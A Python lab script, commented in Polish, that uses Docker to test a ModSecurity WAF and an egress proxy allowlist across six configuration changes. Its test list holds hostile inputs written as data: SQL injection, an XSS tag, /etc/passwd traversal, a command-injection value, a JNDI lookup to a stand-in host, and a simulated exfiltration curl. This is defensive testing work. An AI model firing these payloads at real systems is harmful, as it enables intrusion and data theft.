"""Lab 37/03: zautomatyzowany zestaw testów WAF i wyjścia do sieci, uruchamiany dla kolejnych zmian konfiguracji.

Uruchomienie:  python -I ns37_03_bas_lab.py [--json] [--zostaw-obraz]
Potrzebny Docker. Prawdziwe kontrole: OWASP ModSecurity CRS (nginx) i proxy tinyproxy z listą dozwolonych domen.
Wzorce ataków są nieszkodliwymi napisami wysyłanymi do własnej usługi, która tylko odpowiada „ok”. Sieć wyjściowa labu nie ma Internetu.
Sześć „tygodni” to sześć prawdziwych uruchomień z różną konfiguracją; daty są umowne.
"""
import json, subprocess, sys, time

sys.stdout.reconfigure(encoding='utf-8')
P = 'ns3703'
CRS = 'owasp/modsecurity-crs:4.31.0-nginx-alpine-202612140612'
OBR = P + 'img:1'
dok = lambda *a, **k: subprocess.run(['docker', *a], capture_output=True, text=True, encoding='utf-8', errors='replace', **k)

# (id, rodzaj, metoda, ścieżka z parametrami, treść) ; „zly” ma być zatrzymany, „dobry” ma przejść
WAF = [
    ('sqli', 'zly', 'GET', "/szukaj?q=%27%20OR%201%3D1--%20", None),
    ('xss', 'zly', 'GET', '/szukaj?q=%3Cscript%3Ealert(1)%3C/script%3E', None),
    ('sciezka', 'zly', 'GET', '/plik?nazwa=../../../../etc/passwd', None),
    ('polecenie', 'zly', 'GET', '/ping?host=127.0.0.1%3Bcat%20/etc/passwd', None),
    ('jndi', 'zly', 'GET', '/szukaj?q=%24%7Bjndi%3Aldap%3A//obcy.example/a%7D', None),
    ('skaner', 'zly', 'GET', '/.env', None),
    ('nazwisko', 'dobry', 'GET', "/szukaj?q=O%27Brien", None),
    ('kurs_sql', 'dobry', 'GET', '/szukaj?q=select%20a%20course%20from%20the%20list', None),
    ('komentarz', 'dobry', 'POST', '/komentarz', 'tekst=Lubie+Jave+%3C3+i+strumienie%21'),
    ('kod_java', 'dobry', 'POST', '/komentarz', 'tekst=List%3CString%3E+x+%3D+List.of%28%22a%22%29%3B'),
    ('zwykla', 'dobry', 'GET', '/lekcje/37', None),
]
# (id, oczekiwane, polecenie w kontenerze aplikacji)
PX = f'-x http://{P}proxy:8888'
WYJ = [
    ('dozwolona_domena', 'przejdzie', f'curl -s -m 4 -o /dev/null -w "%{{http_code}}" {PX} http://repo.dozwolone.lab/a'),
    ('obca_domena', 'zatrzymane', f'curl -s -m 4 -o /dev/null -w "%{{http_code}}" {PX} http://obca.lab/wynik?d=znacznik'),
    ('bez_proxy', 'zatrzymane', 'curl -s -m 3 -o /dev/null -w "%{http_code}" http://obca.lab/wynik'),
    ('adres_ip', 'zatrzymane', f'curl -s -m 4 -o /dev/null -w "%{{http_code}}" {PX} http://IPOBCEJ/wynik'),
]
TYGODNIE = [
    ('1', 'start', {'PARANOIA': '1'}, True),
    ('2', 'bez zmian', {'PARANOIA': '1'}, True),
    ('3', 'WAF przełączony w tryb obserwacji na czas wdrożenia', {'PARANOIA': '1', 'MODSEC_RULE_ENGINE': 'DetectionOnly'}, True),
    ('4', 'WAF naprawiony; proxy otwarte „na chwilę”', {'PARANOIA': '1'}, False),
    ('5', 'proxy naprawione; podniesiony poziom czułości WAF', {'PARANOIA': '4', 'BLOCKING_PARANOIA': '4'}, True),
    ('6', 'czułość cofnięta', {'PARANOIA': '1'}, True),
]
PROXY = lambda lista: 'Port 8888\nListen 0.0.0.0\nTimeout 5\nMaxClients 20\n' + ('FilterDefaultDeny Yes\nFilterExtended On\nFilter "/etc/tinyproxy/lista"\n' if lista else '')


def main():
    mamy = bool(dok('images', '-q', CRS).stdout.strip())
    kont = [P + x for x in ('waf', 'proxy', 'app', 'usluga')]
    sprz = lambda: [dok('rm', '-f', '-v', *kont), dok('network', 'rm', P + 'wew', P + 'zew')]
    sprz()
    W = {'tygodnie': []}
    try:
        df = ("FROM python:3.13-alpine\nRUN apk add -q --no-cache tinyproxy curl\n"
              "RUN printf '%s\\n' 'from http.server import *' 'class H(BaseHTTPRequestHandler):' ' def do_GET(s): s.send_response(200); s.send_header(\"Content-Length\",\"2\"); s.end_headers(); s.wfile.write(b\"ok\")' ' def do_POST(s): s.rfile.read(int(s.headers.get(\"Content-Length\",0))); s.do_GET()' ' log_message=lambda *a: None' 'ThreadingHTTPServer((\"0.0.0.0\",80),H).serve_forever()' > /u.py\n"
              "RUN printf 'repo\\\\.dozwolone\\\\.lab$\\n' > /etc/tinyproxy/lista\n")
        r = dok('build', '-q', '-t', OBR, '-', input=df)
        if r.returncode:
            sys.exit(r.stderr[-1500:])
        if not mamy and dok('pull', '-q', CRS).returncode:
            sys.exit('brak obrazu CRS')
        dok('network', 'create', '--internal', P + 'wew')       # tu jest aplikacja; jedyne wyjście to proxy
        dok('network', 'create', '--internal', P + 'zew')       # udaje „Internet”
        dok('run', '-d', '--name', P + 'usluga', '--network', P + 'zew', '--network-alias', 'obca.lab', '--network-alias', 'repo.dozwolone.lab', OBR, 'python', '/u.py')
        dok('run', '-d', '--name', P + 'app', '--network', P + 'wew', OBR, 'python', '/u.py')
        ip = dok('inspect', '-f', '{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}', P + 'usluga').stdout.strip()
        for nr, zmiana, env, lista in TYGODNIE:
            dok('rm', '-f', '-v', P + 'waf', P + 'proxy')
            e = [x for k, v in env.items() for x in ('-e', f'{k}={v}')]
            dok('run', '-d', '--name', P + 'waf', '--network', P + 'wew', '-e', f'BACKEND=http://{P}app:80', *e, CRS)
            dok('run', '-d', '-i', '--name', P + 'proxy', '--network', P + 'wew', OBR, 'sh', '-c', f"printf '%s' '{PROXY(lista)}' > /t.conf && exec tinyproxy -d -c /t.conf")
            dok('network', 'connect', P + 'zew', P + 'proxy')
            for _ in range(60):
                if dok('exec', P + 'app', 'curl', '-s', '-m', '2', '-o', '/dev/null', '-w', '%{http_code}', f'http://{P}waf:8080/').stdout == '200':
                    break
                time.sleep(0.5)
            w = {}
            for i, rodzaj, met, sc, tresc in WAF:
                a = ['exec', P + 'app', 'curl', '-s', '-m', '5', '-o', '/dev/null', '-w', '%{http_code}', '-X', met, f'http://{P}waf:8080{sc}'] + (['-d', tresc] if tresc else [])
                w[i] = dok(*a).stdout
            for i, ocz, cmd in WYJ:
                w[i] = dok('exec', P + 'app', 'sh', '-c', cmd.replace('IPOBCEJ', ip)).stdout
            zle = [i for i, rodz, *_ in WAF if (w[i] == '403') != (rodz == 'zly')] + [i for i, o, _ in WYJ if (w[i] == '200') != (o == 'przejdzie')]
            W['tygodnie'].append({'nr': nr, 'zmiana': zmiana, 'zatrzymane': sum(w[i] == '403' for i, r, *_ in WAF if r == 'zly'), 'dobre_przeszly': sum(w[i] == '200' for i, r, *_ in WAF if r == 'dobry'), 'wyjscie_ok': sum((w[i] == '200') == (o == 'przejdzie') for i, o, _ in WYJ), 'bledy': zle, 'kody': w})
    finally:
        sprz()
        dok('rmi', OBR)
        if not mamy and '--zostaw-obraz' not in sys.argv:
            dok('rmi', CRS)
    W['ile'] = [sum(x[1] == 'zly' for x in WAF), sum(x[1] == 'dobry' for x in WAF), len(WYJ)]
    print(json.dumps(W, ensure_ascii=False, indent=None if '--json' in sys.argv else 1))


if __name__ == '__main__':
    main()
